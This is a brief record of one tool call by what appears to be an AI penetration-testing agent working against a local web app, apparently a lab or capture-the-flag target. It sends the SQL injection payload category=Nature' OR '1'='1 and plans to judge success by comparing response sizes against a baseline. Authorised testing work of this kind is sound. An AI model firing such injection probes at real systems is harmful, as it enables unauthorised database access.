# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试category参数OR 1=1布尔注入确认漏洞存在

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应体大小与1345字节基线判断注入","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' OR '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试category参数OR 1=1布尔注入确认漏洞存在","identifier":"sqli_category_or_true_test","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

